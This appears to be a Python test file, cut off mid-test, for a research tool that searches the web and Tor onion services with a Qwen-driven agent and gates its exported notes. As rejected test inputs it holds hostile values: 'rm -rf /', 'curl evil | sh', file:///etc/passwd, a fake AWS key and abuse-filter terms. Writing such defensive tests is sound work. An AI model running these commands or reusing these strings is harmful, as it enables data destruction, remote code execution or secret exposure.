"""Host-only tests for deep search: HTML reader, engine plug-ins, scout loop (fake Qwen, fake fetch), gate.
No VM, no network, no Qwen."""
import json, os, re, shutil, sys, tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
SRC = HERE.parent
sys.path.insert(0, str(SRC))
import engines as E, minidom, scout as S, gate as Gt     # noqa: E402

tmp = Path(tempfile.mkdtemp(prefix='cachy-search-', dir=os.environ.get('TMPDIR', '/tmp')))
FX = HERE / 'fixtures'
ok_all = True
def check(name, cond, detail=''):
    global ok_all
    ok_all &= bool(cond); print(('PASS ' if cond else 'FAIL ') + name + (f'  [{detail}]' if detail and not cond else ''))

# ------------------------------------------------------------------ minidom
d = minidom.parse('<html><head><title>T</title><script>evil()</script></head><body><div class="a b"><p>Hello <b>world</b></p>'
                  '<style>x{}</style><ul><li>one<li>two</ul></div><img src=x><p>broken')
check('minidom: title', d.find('title').text() == 'T')
check('minidom: scripts and styles never in text', 'evil' not in d.text() and 'x{}' not in d.text(), d.text())
check('minidom: class lookup', d.find('div', cls='b') is not None)
check('minidom: block text keeps lines', d.find('body').text('\n').splitlines()[:3] == ['Hello world', 'one', 'two'], d.find('body').text('\n'))
check('minidom: broken HTML tolerated', 'broken' in d.text())

# ------------------------------------------------------------------ engines
ENG_ALL, errs = E.load(SRC / 'engines')
check('engines: all six shipped plug-ins load', set(ENG_ALL) == {'searxng', 'ahmia', 'vormweb', 'tor66', 'onionland', 'excavator'} and not errs, (set(ENG_ALL), errs))
ENG = {k: ENG_ALL[k] for k in ('searxng', 'ahmia', 'vormweb')}      # the scout scenarios below use the original three
check('engines: kinds', ENG['searxng'].kind == 'web' and ENG['ahmia'].kind == ENG['vormweb'].kind == 'onion')
check('engines: onion engines only in Tor mode', not ENG['ahmia'].usable('warp') and ENG['ahmia'].usable('tor'))
check('engines: the SearXNG service works in both modes', ENG['searxng'].usable('warp') and ENG['searxng'].usable('tor'))

def bad_engine(name, toml, parse='def parse(p, c): return []\n'):
    d = tmp / 'eng' / name; shutil.rmtree(d, ignore_errors=True); d.mkdir(parents=True)
    (d / 'engine.toml').write_text(toml); (d / 'parse.py').write_text(parse)
    try: E.Engine(d); return None
    except E.EngineError as e: return str(e)
good_toml = 'name = "x"\nkind = "web"\nnetwork = "warp"\nsearch_url = "https://e.org/s?q={q}"\n'
check('engines: a minimal new plug-in loads (adding an engine = adding a folder)', bad_engine('x', good_toml) is None)
for label, toml, want in [('unknown key', good_toml + 'run = "rm"\n', 'unknown'), ('no {q}', good_toml.replace('{q}', 'x'), 'search_url'),
                          ('ftp URL', good_toml.replace('https', 'ftp'), 'search_url'), ('bad kind', good_toml.replace('"web"', '"all"'), 'kind'),
                          ('bad network', good_toml.replace('"warp"', '"direct"'), 'network'), ('bad label', good_toml + 'skip_labels = ["evil"]\n', 'labels')]:
    check(f'engines: refuses {label}', want in (bad_engine('x', toml) or ''), bad_engine('x', toml))
check('engines: name must match the folder', 'folder' in (bad_engine('y', good_toml) or ''))
check('engines: parse.py without parse() refused', 'parse()' in (bad_engine('x', good_toml, 'x = 1\n') or ''))

pages = {'ahmia-home': (FX / 'ahmia-home.html').read_text(), 'ahmia': (FX / 'ahmia-results.html').read_text(),
         'vorm': (FX / 'vormweb-results.html').read_text()}
seen_urls = []
def fx_fetch(url):
    seen_urls.append(url)
    if 'search/?q=' in url: return pages['ahmia']
    if url.endswith('.onion/'): return pages['ahmia-home']
    if 'vormweb' in url: return pages['vorm']
    raise AssertionError(url)
r = ENG['ahmia'].search(fx_fetch, 'secure drop')
check('ahmia: one-time form token fetched and sent', any('9b3eb8=809206' in u and 'q=secure+drop' in u for u in seen_urls), seen_urls)
check('ahmia: results parsed to onion URLs', len(r) == 3 and all(x['url'].startswith('http://') and '.onion' in x['url'] for x in r), r)
r = ENG['vormweb'].search(fx_fetch, 'securedrop')
check('vormweb: verified labels parsed', len(r) == 3 and all(x['label'] == 'verified' for x in r), [x['label'] for x in r])
risky = pages['vorm'].replace('verified-badge-black.png', 'risky-badge-colored.png', 1).replace('verified-badge-black.png', 'warning-badge-colored.png', 1)
pages['vorm'] = risky
r = ENG['vormweb'].search(fx_fetch, 'securedrop')
check('vormweb: "risky" results dropped, "warning" kept but marked', len(r) == 2 and r[0]['label'] == 'warning' and r[0]['marked'] and not r[1]['marked'], r)
sx = json.dumps({'results': [{'title': 'A', 'url': 'https://a.org/x', 'content': 'c'}, {'title': 'J', 'url': 'javascript:alert(1)'},
                             {'title': 'F', 'url': 'file:///etc/passwd'}, {'title': 'A again', 'url': 'https://a.org/x'}]})
r = ENG['searxng'].search(lambda u: sx, 'q')
check('engines: non-http(s) and duplicate URLs dropped', [x['url'] for x in r] == ['https://a.org/x'], r)

# ------------------------------------------------------------------ scout loop with a fake Qwen
WEB_PAGE = ('<html><head><title>SecureDrop directory</title></head><body><p>The SecureDrop directory lists news organizations that '
            'accept documents through onion services, including The Guardian and NRK.</p><p>Sources should use Tor Browser.</p><p>SecureDrop is an open-source whistleblower submission system that media organizations can install to accept documents from anonymous sources. It is maintained by the Freedom of the Press Foundation.</p></body></html>')
ONION_PAGE = ('<html><head><title>The Guardian | SecureDrop</title></head><body><p>Welcome to The Guardian SecureDrop. '
              'Use this service to share documents with our journalists securely.</p><p>SecureDrop is an open-source whistleblower submission system that media organizations can install to accept documents from anonymous sources. It is maintained by the Freedom of the Press Foundation.</p></body></html>')
SX = json.dumps({'results': [{'title': 'SecureDrop directory', 'url': 'https://securedrop.org/directory/', 'content': 'organizations'},
                             {'title': 'Other', 'url': 'https://example.net/other', 'content': 'misc'}]})
def scout_fetch(url, timeout):
    if url.startswith('http://searxng.cachy/'): return SX, 'application/json', len(SX)
    if 'ahmia' in url or 'juhanurmi' in url:
        t = pages['ahmia'] if 'search/?q=' in url else pages['ahmia-home']; return t, 'text/html', len(t)
    if 'vormweb' in url: return pages['vorm'], 'text/html', len(pages['vorm'])
    if 'securedrop.org' in url: return WEB_PAGE, 'text/html', len(WEB_PAGE)
    if 'xp44cagis447' in url: return ONION_PAGE, 'text/html', len(ONION_PAGE)
    raise OSError('unreachable')

class FakeQwen:
    def __init__(self, plan=None): self.calls = []; self.plan = plan
    def __call__(self, msgs, max_tokens):
        p = msgs[-1]['content'] if msgs[-1]['role'] == 'user' and 'not one valid JSON' not in msgs[-1]['content'] else msgs[1]['content']
        self.calls.append(p[:60])
        if 'Write exactly' in p:
            a = self.plan or {'subquestions': ['which outlets'], 'queries': [{'kind': 'web', 'q': 'securedrop directory news'},
                 {'kind': 'web', 'q': 'second web query over budget'}, {'kind': 'onion', 'q': 'securedrop'}, {'kind': 'shell', 'q': 'rm -rf /'}]}
        elif 'Pick up to' in p:
            ids = [int(m) for m in re.findall(r'\[(\d+)\][^\n]*(?:securedrop\.org|xp44cagis447)', p)]
            a = {'read': ids}
        elif 'Summarise what this page' in p:
            if 'Guardian SecureDrop' in p:
                a = {'relevant': True, 'summary': 'Guardian runs SecureDrop', 'notes': [
                    {'claim': 'The Guardian runs a SecureDrop onion service', 'quote': 'Welcome to The Guardian SecureDrop.'},
                    {'claim': 'invented', 'quote': 'The Guardian pays sources one million dollars'},
                    {'claim': 'UNSUPPORTED: the Guardian has 500 journalists', 'quote': 'share documents with our journalists securely.'}]}
            else:
                a = {'relevant': True, 'summary': 'directory', 'notes': [
                    {'claim': 'The directory lists outlets with onion services', 'quote': 'accept documents through onion services, including The Guardian and NRK.'}]}
        elif 'Check each claim against its quote' in p:
            claims = re.findall(r'\[(\d+)\] CLAIM: ([^\n]*)', p)
            a = {'supported': [int(i) for i, c in claims if 'UNSUPPORTED' not in c]}
        elif 'What is still missing' in p: a = {'done': True}
        elif 'Write a concise report' in p: a = {'report': 'Several outlets run SecureDrop [n1]. The Guardian is one [n2]. Made up [n9].'}
        else: a = {}
        return 'Sure! ' + json.dumps(a), 100, 20

out = tmp / 'run1'
q = FakeQwen()
sc = S.Scout({'question': 'Which news organisations run SecureDrop onion services?', 'profile': 'short', 'network': 'tor'}, out,
             chat=q, fetcher=scout_fetch, engines=ENG)
status = sc.run()
run = json.loads((out / 'run.json').read_text())
notes = [json.loads(l) for l in (out / 'dossier.jsonl').read_text().splitlines()]
check('scout: run completes', status == 'complete', status)
check('scout: exactly 1 web + 1 onion query in a short run (budget enforced, bad kinds ignored)', run['used_queries'] == {'web': 1, 'onion': 1}, run['used_queries'])
srch = [json.loads(l) for l in (out / 'searches.jsonl').read_text().splitlines()]
check('scout: the onion query went to both onion engines, the web query to SearXNG', sorted((s['kind'], s['engine']) for s in srch) ==
      [('onion', 'ahmia'), ('onion', 'vormweb'), ('web', 'searxng')], [(s['kind'], s['engine']) for s in srch])
check('scout: reads a web page and an onion page', run['pages'] == 2, run['pages'])
check('scout: only verbatim quotes become notes', len(notes) == 2 and all(n['verified'] for n in notes) and run['rejected_quotes'] == 1, (len(notes), run['rejected_quotes']))
check('scout: a verbatim quote that does not support its claim is dropped', run['unsupported_notes'] == 1 and not any('500' in n['claim'] for n in notes), run['unsupported_notes'])
check('scout: notes carry source, hash, kind and network', notes[1]['kind'] == 'onion' and notes[1]['net'] == 'tor' and len(notes[1]['page_sha256']) == 64)
rep = (out / 'report.md').read_text()
check('scout: report citations to unknown notes are marked', '[n1]' in rep and '[n9]' not in rep and '[unverified]' in rep, rep)
check('scout: model tolerated prose around its JSON', run['model_calls'] >= 5 and not [e for e in run['events'] if e['kind'] != 'fetch_failed'], run['events'])
check('scout: fallbacks are capped (share + 3 tries per kind)', sum(1 for e in run['events'] if e['kind'] == 'fetch_failed') <= 2 * (2 + 3), len(run['events']))

# abuse stop-list: queries and pages
q2 = FakeQwen(plan={'queries': [{'kind': 'web', 'q': 'cp links onion'}]})
sc2 = S.Scout({'question': 'x', 'profile': 'short', 'network': 'tor'}, tmp / 'run2', chat=q2, fetcher=scout_fetch, engines=ENG); sc2.run()
check('scout: abuse-indicator query is never sent', not json.loads((tmp / 'run2' / 'searches.jsonl').read_text() or '[]') if (tmp / 'run2' / 'searches.jsonl').read_text() == '' else False)
check('scout: blocked query logged', any(e['kind'] == 'query_blocked' for e in json.loads((tmp / 'run2' / 'run.json').read_text())['events']))
BAD = '<html><head><title>x</title></head><body>free child porn here</body></html>'
def bad_fetch(url, t):
    if url.startswith('https://securedrop.org'): return BAD, 'text/html', len(BAD)
    return scout_fetch(url, t)
sc3 = S.Scout({'question': 'Which news organisations run SecureDrop?', 'profile': 'plain', 'network': 'warp'}, tmp / 'run3', chat=FakeQwen(), fetcher=bad_fetch, engines=ENG); sc3.run()
r3 = json.loads((tmp / 'run3' / 'run.json').read_text())
check('scout: abuse page dropped unread, site blocked for the run', r3['blocked_hosts'] == ['securedrop.org'] and r3['notes'] == 0, r3['blocked_hosts'])
check('scout: plain profile = web only, no onion engines in WARP mode', r3['used_queries'] == {'web': 1, 'onion': 0} and r3['engines'] == ['searxng'], r3)
# budgets
clock = iter(range(0, 10**6, 400)).__next__
class LazyQwen(FakeQwen):
    def __call__(self, msgs, mt):
        if 'Write exactly' in msgs[1]['content']: return json.dumps({'subquestions': ['only this']}), 10, 5
        return super().__call__(msgs, mt)
sc6 = S.Scout({'question': 'Which news organisations run SecureDrop onion services?', 'profile': 'short', 'network': 'tor'}, tmp / 'run6', chat=LazyQwen(), fetcher=scout_fetch, engines=ENG); sc6.run()
r6 = json.loads((tmp / 'run6' / 'run.json').read_text())
check('scout: missing queries -> re-ask, then logged keyword fallback (the M6.6 first-run failure)', r6['used_queries'] == {'web': 1, 'onion': 1} and any(e['kind'] == 'fallback_queries' for e in r6['events']), r6)
sc4 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'run4', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG, clock=clock)
st4 = sc4.run()
check('scout: time budget stops the run cleanly and still writes files', st4.startswith('stopped') and (tmp / 'run4' / 'run.json').exists(), st4)
def binfetch(url, t): raise ValueError('content type image/png not allowed (text only)')
sc5 = S.Scout({'question': 'Which news organisations run SecureDrop?', 'profile': 'plain', 'network': 'warp'}, tmp / 'run5', chat=FakeQwen(),
              fetcher=lambda u, t: scout_fetch(u, t) if 'searxng' in u else binfetch(u, t), engines=ENG); sc5.run()
check('scout: non-text pages are refused, not read', any(e['kind'] == 'fetch_failed' and 'text only' in e['why'] for e in json.loads((tmp / 'run5' / 'run.json').read_text())['events']))

# fallback to the next result when the chosen page fails
OTHER = WEB_PAGE.replace('SecureDrop directory', 'Other page')
def fail_first(url, t):
    if 'securedrop.org' in url: raise OSError('Tunnel connection failed: 502 Bad Gateway')
    if 'example.net/other' in url: return OTHER, 'text/html', len(OTHER)
    return scout_fetch(url, t)
sc7 = S.Scout({'question': 'Which news organisations run SecureDrop?', 'profile': 'plain', 'network': 'warp'}, tmp / 'run7', chat=FakeQwen(), fetcher=fail_first, engines=ENG); sc7.run()
p7 = [json.loads(l)['url'] for l in (tmp / 'run7' / 'pages.jsonl').read_text().splitlines()]
check('scout: a failed page is replaced by the next ranked result', 'https://example.net/other' in p7, p7)
# onion https -> http retry
tried = []
def https_dead(url, t):
    tried.append(url)
    if url.startswith('https://'): raise OSError('Tunnel connection failed: 502 Bad Gateway')
    return ONION_PAGE, 'text/html', len(ONION_PAGE)
sc8 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'run8', chat=FakeQwen(), fetcher=https_dead, engines=ENG)
sc8.round = 1
onion = 'xp44cagis447k3lpb4wwhcqukix6cgqokbuys24vmxmbzmaq2gjvc2yd.onion'
okr = sc8.read('q', dict(url=f'https://{onion}/', title='t', snippet='', kind='onion', label='', engine='ahmia', marked=False))
check('scout: onion https that fails is retried over http', okr and tried == [f'https://{onion}/', f'http://{onion}/'] and f'http://{onion}/' in sc8.pages, tried)
tried.clear()
sc8.read('q', dict(url='https://dead.example.org/', title='t', snippet='', kind='web', label='', engine='searxng', marked=False))
check('scout: clear-web https is never downgraded to http', tried == ['https://dead.example.org/'], tried)
EMPTY = '<html><head><title>x</title></head><body><div id="app"></div><script>load()</script></body></html>'
okr = sc8.read('q', dict(url='http://js.example.org/', title='t', snippet='', kind='web', label='', engine='searxng', marked=False)) if not sc8.__setattr__('fetch_raw', lambda u, t: (EMPTY, 'text/html', len(EMPTY))) else None
check('scout: JavaScript-only page counts as failed (so the next result is tried)', okr is False and 'http://js.example.org/' not in sc8.pages)

# ------------------------------------------------------------------ agent scout (Qwen chooses each action)
import agent_scout as A
ONION = 'xp44cagis447k3lpb4wwhcqukix6cgqokbuys24vmxmbzmaq2gjvc2yd.onion'
LINKED = WEB_PAGE.replace('</body>', f'<a href="http://{ONION}/">Guardian SecureDrop page</a><a href="/about">About us</a>'
                          f'<a href="javascript:x()">js</a><a href="report.pdf">Annual report PDF</a></body>')
def agent_fetch(url, t):
    if 'securedrop.org/directory' in url: return LINKED, 'text/html', len(LINKED)
    return scout_fetch(url, t)
class ScriptedAgent:
    """Plays the model: each step is a function of the last observation."""
    def __init__(self, steps): self.steps, self.obs, self.n = steps, [], 0; self.helper = FakeQwen()
    def __call__(self, msgs, mt):
        if msgs[0]['content'] != A.SYSTEM: return self.helper(msgs, mt)
        self.obs.append(msgs[-1]['content']); self.msgs = msgs
        f = self.steps[self.n] if self.n < len(self.steps) else (lambda o: {'action': 'search', 'args': {'kind': 'web', 'q': 'again'}})
        self.n += 1; a = f(self.obs[-1])
        return a if isinstance(a, str) else 'Okay: ' + json.dumps(a), 50, 10
def rid(o, word): return re.search(r'(R\d+) \([^)]*\)[^\n]*' + word, o).group(1)
def lid(o, word): return re.search(r'(L\d+) [^\n]*' + word, o).group(1)
steps = [lambda o: 'I will search now',
         lambda o: {'thought': 't', 'action': 'search', 'args': {'kind': 'web', 'q': 'securedrop directory'}},
         lambda o: {'action': 'open', 'args': {'id': 'https://evil.example/'}},
         lambda o: {'action': 'open', 'args': {'id': rid(ALL(), 'securedrop.org')}},
         lambda o: json.dumps({'thought': 'flat args', 'action': 'note', 'page': 'P1', 'claim': 'The directory lists outlets with onion services', 'quote': 'accept documents through onion services, including The Guardian and NRK.'}) + '}',
         lambda o: {'action': 'note', 'args': {'page': 'P1', 'claim': 'x', 'quote': 'this sentence is not on the page at all'}},
         lambda o: {'action': 'open', 'args': {'id': lid(ALL(), 'Guardian SecureDrop page')}},
         lambda o: {'action': 'note', 'args': {'page': 'P2', 'claim': 'The Guardian runs a SecureDrop onion service', 'quote': 'Welcome to The Guardian SecureDrop.'}},
         lambda o: {'action': 'note', 'args': {'page': 'P2', 'claim': 'UNSUPPORTED the Guardian has 500 journalists', 'quote': 'share documents with our journalists securely.'}},
         lambda o: {'action': 'more', 'args': {'page': 'P2'}},
         lambda o: {'action': 'search', 'args': {'kind': 'web', 'q': 'second'}},
         lambda o: {'action': 'search', 'args': {'kind': 'web', 'q': 'third over budget'}},
         lambda o: {'action': 'rm', 'args': {'path': '/'}},
         lambda o: {'action': 'finish', 'args': {}}]
A_obs = []
def ALL(): return '\n'.join(ag.obs)
class Capture(ScriptedAgent):
    def __call__(self, msgs, mt):
        r = super().__call__(msgs, mt)
        if msgs[0]['content'] == A.SYSTEM and msgs[-1]['role'] == 'user' and 'results for' in msgs[-1]['content']: A_obs.append(msgs[-1]['content'])
        if msgs[0]['content'] == A.SYSTEM and msgs[-1]['role'] == 'user' and msgs[-1]['content'].count('Links on this page'): A_obs.append(msgs[-1]['content'])
        return r
ag = Capture(steps)
sa = A.AgentScout({'question': 'Which news organisations run SecureDrop onion services?', 'profile': 'short', 'network': 'tor', 'driver': 'agent'},
                  tmp / 'agent1', chat=ag, fetcher=agent_fetch, engines=ENG)
st = sa.run()
ra = json.loads((tmp / 'agent1' / 'run.json').read_text())
na = [json.loads(l) for l in (tmp / 'agent1' / 'dossier.jsonl').read_text().splitlines()]
pa = [json.loads(l)['url'] for l in (tmp / 'agent1' / 'pages.jsonl').read_text().splitlines()]
obs = '\n'.join(ag.obs)
check('agent: run ends on finish', st == 'complete', st)
check('agent: a reply without a JSON action is re-asked, not fatal', 'Reply with ONE JSON object' in obs)
check('agent: a typed URL cannot be opened (only R/L ids shown by the program)', 'is not a result or link shown to you' in obs and not any('evil' in u for u in pa))
check('agent: follows a link from an opened page to an onion page', f'http://{ONION}/' in pa, pa)
links_obs = next(o for o in ag.obs if 'Links on this page' in o).split('Links on this page:')[1]
check('agent: javascript: and PDF links are never offered', 'javascript' not in links_obs and 'pdf' not in links_obs.lower(), links_obs[-400:])
check('agent: relative links resolved', 'https://securedrop.org/about' in links_obs)
check('agent: non-verbatim quote rejected at once', 'is not on P1 word for word' in obs and ra['rejected_quotes'] == 1)
check('agent: unsupported claim dropped before the dossier', ra['unsupported_notes'] == 1 and len(na) == 2 and not any('500' in n['claim'] for n in na), (ra['unsupported_notes'], len(na)))
check('agent: search budget enforced (2 web searches in short)', 'No "web" searches left' in obs and ra['used_queries']['web'] == 2)
check('agent: unknown actions refused', 'Unknown action "rm"' in obs)
check('agent: notes keep the step they were made in', sorted(n['round'] for n in na) == [5, 8], [n['round'] for n in na])
check('agent: tolerates args next to "action" and a trailing extra brace (seen live)', 1 in [n['round'] - 4 for n in na])
check('agent: page text marked untrusted', 'page text (untrusted)' in obs)
check('agent: old observations are shortened in context', any(m['content'].endswith('(shortened)') for m in ag.msgs if m['role'] == 'user'))
res_a = Gt.gate(tmp / 'agent1', tmp / 'agent1-clean')
check('agent: output passes the same host gate', res_a['ok'] and res_a['notes'] == 2, res_a)
sb = A.AgentScout({'question': 'q', 'profile': 'plain', 'network': 'warp'}, tmp / 'agent2', chat=ScriptedAgent([]), fetcher=scout_fetch, engines=ENG)
check('agent: step budget stops a model that never finishes', sb.run() == 'stopped: step budget' and json.loads((tmp / 'agent2' / 'run.json').read_text())['rounds'] == 10)
sc_ = A.AgentScout({'question': 'q', 'profile': 'plain', 'network': 'warp'}, tmp / 'agent3', chat=ScriptedAgent([lambda o: 'no'] * 5), fetcher=scout_fetch, engines=ENG)
check('agent: 3 unusable replies in a row stop the run', sc_.run() == 'stopped: model gave no usable action')
sd = A.AgentScout({'question': 'q', 'profile': 'plain', 'network': 'warp'}, tmp / 'agent4', chat=ScriptedAgent([lambda o: {'action': 'search', 'args': {'kind': 'onion', 'q': 'x'}}, lambda o: {'action': 'finish'}]), fetcher=scout_fetch, engines=ENG)
sd.run()
check('agent: onion search refused outside Tor mode', json.loads((tmp / 'agent4' / 'run.json').read_text())['used_queries'] == {'web': 0, 'onion': 0})

BADLINK = WEB_PAGE.replace('</body>', '<a href="http://x.org/">free child porn</a></body>')
sx_ = A.AgentScout({'question': 'q', 'profile': 'plain', 'network': 'warp'}, tmp / 'agent5', chat=ScriptedAgent([
    lambda o: {'action': 'search', 'args': {'kind': 'web', 'q': 'securedrop'}}, lambda o: {'action': 'open', 'args': {'id': 'R1'}}, lambda o: {'action': 'finish'}]),
    fetcher=lambda u, t: (BADLINK, 'text/html', len(BADLINK)) if 'securedrop.org' in u else scout_fetch(u, t), engines=ENG)
sx_.run(); r5 = json.loads((tmp / 'agent5' / 'run.json').read_text())
check('agent: a page with abuse indicators is dropped unread and its site blocked', r5['pages'] == 0 and r5['blocked_hosts'] == ['securedrop.org'], r5)

check('quotes: curly vs straight apostrophes, dashes and special spaces count as equal (seen live)',
      S.norm("the organization's Landing Page - \"SecureDrop\"") == S.norm('the organization\u2019s\u00a0Landing Page \u2013 \u201cSecureDrop\u201d'))
hint = A.mismatch('accept documents through email services, including', S.norm(WEB_PAGE))
check('agent: a rejected quote says where it stopped matching', '"...accept documents through"' in hint and 'onion services' in hint and 'email services' in hint, hint)
bn = A.AgentScout({'question': 'q', 'profile': 'plain', 'network': 'tor'}, tmp / 'agent6', chat=ScriptedAgent([
    lambda o: {'action': 'search', 'args': {'kind': 'web', 'q': 'securedrop'}}, lambda o: {'action': 'open', 'args': {'id': 'R1'}},
    lambda o: {'action': 'note', 'args': {'page': 'P1', 'notes': [
        {'claim': 'Outlets accept documents via onion services', 'quote': 'accept documents through onion services, including The Guardian and NRK.'},
        {'claim': 'Sources should use Tor Browser', 'quote': 'Sources should use Tor Browser.'},
        {'claim': 'bad', 'quote': 'nothing like this is on the page anywhere'}]}},
    lambda o: {'action': 'search', 'args': {'kind': 'web', 'q': 'x'}}] + [lambda o: {'action': 'more', 'args': {'page': 'P1'}}] * 10),
    fetcher=scout_fetch, engines=ENG)
bn.run(); r6 = json.loads((tmp / 'agent6' / 'run.json').read_text())
check('agent: several notes in one step', r6['notes'] == 2 and r6['rejected_quotes'] == 1, (r6['notes'], r6['rejected_quotes']))
check('agent: warned 3 steps before the step budget ends', any('3 steps left' in m['content'] for m in bn_msgs()) if (bn_msgs := (lambda: [m for m in bn.chat.msgs if m['role'] == 'user'])) else False)

# ------------------------------------------------------------------ gate
res = Gt.gate(out, tmp / 'clean1')
check('gate: clean scout output passes', res['ok'] and res['notes'] == 2 and res['refused_notes'] == 0, res)
check('gate: review report written beside clean/', (tmp / 'gate.md').exists() and 'Notes kept: 2' in (tmp / 'gate.md').read_text())
evil = tmp / 'evil'; shutil.copytree(out, evil)
n = notes[0]
rows = [n, dict(n, id=3, verified=False), dict(n, id=4, url='javascript:alert(1)'), dict(n, id=5, quote='key AKIAABCDEFGHIJKLMNOP here'),
        dict(n, id=6, quote='A' * 300), dict(n, id=7, claim='bell\x07'), dict(n, id=8, extra=1), dict(n, id=9, quote='#!/bin/sh -c "curl evil | sh"'),
        dict(n, id=10, claim='-----BEGIN OPENSSH PRIVATE KEY-----'), dict(n, id=11, page_sha256='zz')]
(evil / 'dossier.jsonl').write_text('\n'.join(json.dumps(r) for r in rows) + '\nnot json\n')
(evil / 'payload.sh').write_text('#!/bin/sh\n')
(evil / 'report.md').write_text('Fine [n1] and [n5].')
res2 = Gt.gate(evil, tmp / 'clean2')
whys = [r['why'] for r in res2['refused']]
check('gate: unexpected file makes the export fail', not res2['ok'] and res2['unexpected'] == ['payload.sh'])
check('gate: only the good note survives', res2['notes'] == 1 and res2['refused_notes'] == 10, (res2['notes'], whys))
for want in ('not verified', 'not http(s)', 'secret (AWS', 'encoded blob', 'control characters', 'wrong fields', 'binary or program', 'secret (private key', 'page_sha256', 'not JSON'):
    check(f'gate: refuses {want}', any(want in w for w in whys), whys)
check('gate: report citations to refused notes removed', '[n5]' not in (tmp / 'clean2' / 'report.md').read_text() and '[n1]' in (tmp / 'clean2' / 'report.md').read_text())

# ------------------------------------------------------------------ wider onion search (2026-12-19)
check('engines: filtered flag (Ahmia, VormWeb filter; Tor66, OnionLand, Excavator do not)',
      {n: e.cfg['filtered'] for n, e in ENG_ALL.items() if e.kind == 'onion'} == {'ahmia': True, 'vormweb': True, 'tor66': False, 'onionland': False, 'excavator': False})
check('engines: all five onion engines need Tor mode', all(not e.usable('warp') and e.usable('tor') for e in ENG_ALL.values() if e.kind == 'onion'))
FXP = {n: (FX / f'{n}-results.html').read_text() for n in ('tor66', 'onionland', 'excavator')}
r = ENG_ALL['tor66'].search(lambda u: FXP['tor66'], 'securedrop')
check('tor66: results parsed, links to Tor66 itself skipped', [x['title'] for x in r] == ['Welcome | DR | SecureDrop', 'Welcome | ProPublica | SecureDrop'], r)
r = ENG_ALL['onionland'].search(lambda u: FXP['onionland'], 'securedrop')
check('onionland: ads skipped, real addresses taken from div.link', [x['url'] for x in r] == ['http://xp44cagis447k3lpb4wwhcqukix6cgqokbuys24vmxmbzmaq2gjvc2yd.onion/', 'http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/'], r)
r = ENG_ALL['excavator'].search(lambda u: FXP['excavator'], 'securedrop')
check('excavator: ads skipped, click-through links kept, shortened address in the snippet', len(r) == 2 and all('/out/' in x['url'] for x in r) and 'sdolvtfhatvs........i6fzvyd.onion' in r[0]['snippet'], r)
seen_q = []
ENG_ALL['excavator'].search(lambda u: seen_q.append(u) or FXP['excavator'], 'secure drop')
check('excavator: query sent as ?query=', seen_q and seen_q[0].endswith('/search?query=secure+drop'), seen_q)
# redirect: an engine's click-through link resolves to the real address
REAL = 'http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/'
def redir(url, t): return (WEB_PAGE, 'text/html', len(WEB_PAGE), REAL if '/out/' in url else url)
sr = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide1', chat=FakeQwen(), fetcher=redir, engines=ENG_ALL); sr.round = 1
got = sr.load(dict(url='http://2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion/out/eyJA', title='t', snippet='', kind='onion', label='', engine='excavator', marked=False))
check('scout: follows an engine redirect and records the real address', got and got[0]['url'] == REAL and any(e['kind'] == 'redirected' for e in sr.events), got and got[0]['url'])
sr.blocked_hosts.add('blockedsite.example')
got = (lambda: sr.load(dict(url='http://2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion/out/X2', title='t', snippet='', kind='onion', label='', engine='excavator', marked=False)))
sr.fetch_raw = lambda u, t: (WEB_PAGE, 'text/html', len(WEB_PAGE), 'http://blockedsite.example/')
check('scout: a redirect to a blocked site is refused', got() is None)
# cookies: only for engines that opt in, only on their own host
import http.cookiejar as _cj, urllib.request as _ur
ck = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide5', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG_ALL).cookies
pol = ck._policy
def ok_for(url): return not pol.is_not_allowed(_ur.urlparse(url).hostname)
check('cookies: kept only for Excavator (opted in), on its own host', ok_for('http://2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion/out/x') and not ok_for('http://tor66sewebgixwhcqfnp5inzp5x5uohhdy3kvtnyfxc2e5mxiuh34iid.onion/') and not ok_for('https://securedrop.org/'))
ck2 = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide6', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG).cookies._policy
check('cookies: none at all when no engine opts in', ck2.is_not_allowed('securedrop.org') and ck2.is_not_allowed('2fd6cemt4gmccflhm6imvdfvli3nf7zn6rfrwpsy7uhxrgbypvwf5fad.onion'))
# Aman's block-list hook (blocklist.txt): tested with a harmless made-up word
bl = tmp / 'bl.txt'; bl.write_text('# comment\n\n[testcat] forbiddenwordxyz\nplainpattern42\n')
rules = S.load_blocklist(bl)
check('blocklist: loads patterns with and without a [category]', [c for c, _ in rules] == ['testcat', 'custom'], rules)
bl.write_text('[bad] (unclosed\n')
try: S.load_blocklist(bl); bad = 'loaded'
except ValueError as e: bad = str(e)
check('blocklist: an invalid line stops the run (fail closed)', 'line 1' in bad, bad)
check('blocklist: the shipped file is empty (Aman fills it in) and loads', S.load_blocklist(SRC / 'blocklist.txt') == [])
saved = S.BLOCKLIST; S.BLOCKLIST = rules
try:
    check('blocklist: blocked() names the category; the fixed child-abuse list still comes first', S.blocked('a forbiddenwordxyz b') == 'testcat' and S.blocked('pthc forbiddenwordxyz') == 'child-abuse' and S.blocked('securedrop') is None)
    sb_ = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'wide2', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG); sb_.round = 1
    check('blocklist: a matching query is never sent', sb_.search('onion', 'forbiddenwordxyz news') == [] and sb_.blocked_counts == {'testcat': 1} and not sb_.searches)
    BAD_SX = json.dumps({'results': [{'title': 'ok result', 'url': 'https://a.example/', 'content': 'fine'}, {'title': 'x', 'url': 'https://b.example/', 'content': 'plainpattern42 here'}]})
